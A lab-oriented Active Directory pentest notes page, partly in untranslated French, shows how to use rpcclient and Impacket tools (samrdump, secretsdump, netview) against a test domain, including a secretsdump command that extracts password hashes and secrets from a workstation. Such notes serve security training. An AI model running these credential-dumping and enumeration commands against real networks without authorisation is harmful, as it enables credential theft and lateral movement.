---
description: >-
  Active Directory security notes for Impacket and rpcclient, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: magnifying-glass
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Impacket and rpcclient

### Configuration DNS locale

On the Linux machine, we add the DNS resolutions in `/etc/hosts`:

{% code overflow="wrap" %}
```bash
172.16.0.10 WS01.whoami.local
172.16.0.20 WS02.whoami.local
172.16.0.100 DC01.whoami.local
```
{% endcode %}

This allows machine names to be used instead of IP addresses.

### Enumeration with rpcclient

Connection with a domain user:

{% code overflow="wrap" %}
```bash
rpcclient -U "whoami\user1" WS01.whoami.local
```
{% endcode %}

`rpcclient` permet d’interroger certains services RPC Windows.

It can be used to list:

* users;
* groups;
* certaines informations SAM ;
* certain domain information depending on the rights available.

<figure><img src="../../.gitbook/assets/image (3197).png" alt=""><figcaption></figcaption></figure>

### Enumeration with Impacket

#### sync dump

{% code overflow="wrap" %}
```bash
samrdump.py 'whoami/user2'@WS02.whoami.local
```
{% endcode %}

`samrdump.py` allows you to list SAM information accessible remotely.

<figure><img src="../../.gitbook/assets/image (3198).png" alt=""><figcaption></figcaption></figure>

#### secretsdump

{% code overflow="wrap" %}
```bash
secretsdump.py 'whoami/user2'@WS02.whoami.local
```
{% endcode %}

`secretsdump.py` is more sensitive: it is used to extract secrets or hashes when the user has the necessary rights.

In a lab, you can test with a user with elevated permissions.

### Listen to sessions with NetView

{% code overflow="wrap" %}
```bash
netview.py 'whoami/administrador' -target WS01.whoami.local
```
{% endcode %}

This command allows you to observe certain sessions or connections linked to a target machine.

Then, we can create an SMB connection to the machine:

{% code overflow="wrap" %}
```bash
dir \\WS01\c$
```
{% endcode %}

If a session is established, it may be visible with the enumeration tools.

<figure><img src="../../.gitbook/assets/image (3199).png" alt=""><figcaption></figcaption></figure>
